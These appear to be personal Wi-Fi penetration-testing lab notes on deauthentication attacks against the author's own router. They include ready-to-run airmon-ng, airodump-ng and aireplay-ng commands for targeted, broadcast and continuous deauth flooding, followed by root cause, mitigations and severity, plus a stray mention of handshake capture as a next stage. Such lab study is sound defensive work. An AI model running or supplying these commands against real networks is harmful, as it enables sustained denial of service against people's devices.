# Wi-Fi VAPT — Attack Plan (Table of Contents)

**Goal:** Sabotage / Denial-of-Service only (not data theft, not credential harvesting)

| # | Attack | Status |
|---|---|---|
| 1 | Wi-Fi Deauthentication (Deauth) Attacks | ✅ Done |
| 2 | Rogue DHCP / ARP Spoofing | 🔲 Next |
| 3 | Router Hijacking or DoS | 🔲 Pending |
| 4 | Signal Jamming / Channel Flooding | 🔲 Pending (theory only — RF transmission is a legal violation) |

# Wi-Fi Deauthentication Attack — Lab Notes
**Goal:** Sabotage / Denial-of-Service (disconnect target device(s) from own test network)
**Scope:** Own router + own devices only

---

## 1. Where This Attack Lives in the Network

```
ISP ====[cable/fiber]====> Router ----[wireless]---- Device (phone/laptop)
        (wired, not attacked)        (wireless, THIS is the attack surface)
```

The attack only applies to the **wireless hop** (Router ↔ Device). Wi-Fi is a shared radio medium — every frame travels through open air, so anyone in range can listen or inject, regardless of encryption.

---

## 2. Normal Connection Flow (Baseline)

```
Device                          Router
  |-- Beacon (always on) --------|   Step 1: Router announces itself (SSID, BSSID, channel)
  |-- Auth Request -------------->|
  |<-- Auth Response -------------|   Step 2: Basic handshake, no real security check yet
  |-- Assoc Request -------------->|
  |<-- Assoc Response ------------|   Step 2: Device assigned an Association ID
  |-- 4-way handshake (x4 msgs) --|   Step 3: Shared session key derived from Wi-Fi password
  |<===== Encrypted Data =======>|   Step 4: Actual traffic, now encrypted
```

**Key distinction:**
- **Encrypted** = content is scrambled (protects *what* is said)
- **Authenticated** = origin is verified (protects *who* said it)

Steps 1–2 (Beacon, Auth, Assoc) and the Deauth frame all belong to the same category: **802.11 management frames**. In classic WPA2 (no PMF/802.11w), management frames are sent **unencrypted AND unauthenticated** — anyone can forge one. Data (Step 4) is encrypted, but that protection never covers management frames.

---

## 3. The Attack Itself

```
Device                          Router
  |-- Beacon ---------------------|
  |-- Auth / Assoc --------------→|
  |<===== Encrypted Data =======>|   ← device is connected, working normally

         ⚡ ATTACKER INJECTS ⚡
         Forged Deauth Frame (claims Source = Router's MAC)
                    ↓
  |<-- DEAUTH --------------------|   ← device forced to Disconnected state
  (device auto-retries → goes back through Steps 1–2)
```

**Flow:** `Connected → inject fake Deauth → Kicked to Disconnected → auto-retry connection`

**Sabotage variant (this lab's goal):** repeat the injection continuously so the device can never stabilize — a sustained Denial of Service, not a one-time blip.

### Forged frame structure
```
┌──────────────────────────────────────────┐
│ Frame Type/Subtype: Management / Deauth   │
│ Destination Address: [Victim's MAC]       │  ← who gets kicked
│ Source Address: [Router's BSSID]          │  ← FORGED, claims to be the router
│ BSSID: [Router's BSSID]                   │
│ Reason Code: e.g. 7                       │
└──────────────────────────────────────────┘
```
Nothing in the protocol verifies the Source Address field — the victim's radio trusts it on claim alone.

### How injection actually works (under the hood)
Tools like `aireplay-ng` bypass the normal OS network stack entirely. They build the raw 802.11 frame byte-by-byte and hand it directly to the wireless driver's packet-injection interface (requires monitor mode), which pushes it straight to the radio. No "is this a legitimate connection" check happens — it's a raw broadcast, not a data transmission.

---

## 4. Two Things Needed: Find the Target, Then Inject

### 4a. Finding connected devices (passive, no hacking required)
MAC addresses in frame headers are **never encrypted**, even when the payload is. So just listening (monitor mode) reveals:
- Router's BSSID, channel, SSID (from Beacons)
- Every connected client's MAC address (from Data frame headers)

### 4b. Injecting the forged Deauth frame
Needs: target MAC + router's BSSID + same channel + monitor-mode adapter with injection support.

---

## 5. Practical Lab Steps (What Was Actually Run)

### Prerequisites
```bash
uname -a                                   # confirm Kali/Linux
iw list | grep -A 10 "Supported interface modes"   # confirm "monitor" is listed
iwconfig                                   # list interfaces + current mode
lsusb                                      # confirm external adapter present
sudo airmon-ng                             # confirm driver/chipset per interface
```

**Hardware note:** Internal Intel chipsets generally do **not** support injection. External USB adapters (e.g. TP-Link TL-WN722N v2/v3, Realtek RTL8188EUS) support monitor mode for *listening* reliably; injection reliability on this exact chipset can be inconsistent with the default `rtl8xxxu` driver — a known limitation, not a configuration mistake.

### Step 1 — Enable monitor mode
```bash
sudo airmon-ng check kill      # stops NetworkManager etc. (Wi-Fi icon disappears — expected)
sudo airmon-ng start wlan1     # renames interface, e.g. wlan1mon
iwconfig                       # confirm Mode:Monitor
```
**Recovery note:** if Wi-Fi icon vanishes afterward, that's `NetworkManager` being stopped, not broken hardware:
```bash
sudo systemctl start NetworkManager
rfkill list                    # check for Soft/Hard blocked
sudo rfkill unblock all        # if blocked
```

### Step 2 — Discover networks + connected devices
```bash
sudo airodump-ng wlan1mon
```
Identify own router's row by ESSID → note **BSSID** and **CH** (channel).

### Step 3 — Scope to just the target router
```bash
sudo airodump-ng --bssid <ROUTER_BSSID> -c <CHANNEL> wlan1mon
```
Bottom table (STATION) lists connected client MACs. Confirm which MAC is which real device by toggling its Wi-Fi off/on and watching it disappear/reappear from the list.

### Step 4 — Inject the Deauth frame
**Targeted (single device):**
```bash
sudo aireplay-ng --deauth 10 -a <ROUTER_BSSID> -c <TARGET_CLIENT_MAC> wlan1mon
```
**Broadcast (all connected devices at once — no `-c` flag):**
```bash
sudo aireplay-ng --deauth 10 -a <ROUTER_BSSID> wlan1mon
```
**Sustained/continuous (`0` = unlimited, not zero packets):**
```bash
sudo aireplay-ng --deauth 0 -a <ROUTER_BSSID> wlan1mon
```
Stop anytime with `Ctrl+C`.

### Observed result
- Short burst (10 frames): brief, self-healing blip (~1 sec)
- Continuous (`--deauth 0`): device enters a permanent kick→retry→kick loop — real, sustained DoS for as long as the attack runs and the attacker stays in radio range (~10–30m indoors typical)

---

## 6. Root Cause, Mitigation, Severity

**Root cause:** 802.11 management frames (Deauth included) have no built-in authentication or encryption in standard WPA2 — any Source/Destination MAC field can be forged, and the receiver has no way to verify origin.

**Mitigations:**
| Mitigation | Effect |
|---|---|
| 802.11w / Protected Management Frames (PMF) | Cryptographically signs management frames — forged frames without a valid signature are dropped |
| WPA3 | Makes PMF mandatory |
| WPA2 + PMF enabled manually | Partial protection on existing WPA2 networks |
| WIDS/WIPS (enterprise) | Detects/alerts on abnormal deauth floods |
| Client-side | No meaningful defense — fix must happen at AP/protocol level |

**Severity:** Not a single CVE — a protocol-level design flaw (802.11/802.11i). Typical CVSS v3.1 scoring for related advisories: **~5.3 (Medium)** — `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L`. Only Availability is impacted (no data theft/modification), impact is temporary/recoverable, and it requires physical radio proximity (not remotely exploitable over the internet). Severity rises sharply only if deauth is chained into a handshake-capture → offline-cracking attack (not this lab's goal).

next step of this attack Stage 3 (handshake capture)?

---

## 7. Next Attacks in the Build Order (Not Yet Covered)
1. ~~Wi-Fi Deauthentication~~ ✅ this document
2. Rogue DHCP / ARP Spoofing
3. Router Hijacking / DoS
4. Signal Jamming / Channel Flooding *(theory only — RF transmission is a regulatory violation even on own property)*

network vapt 
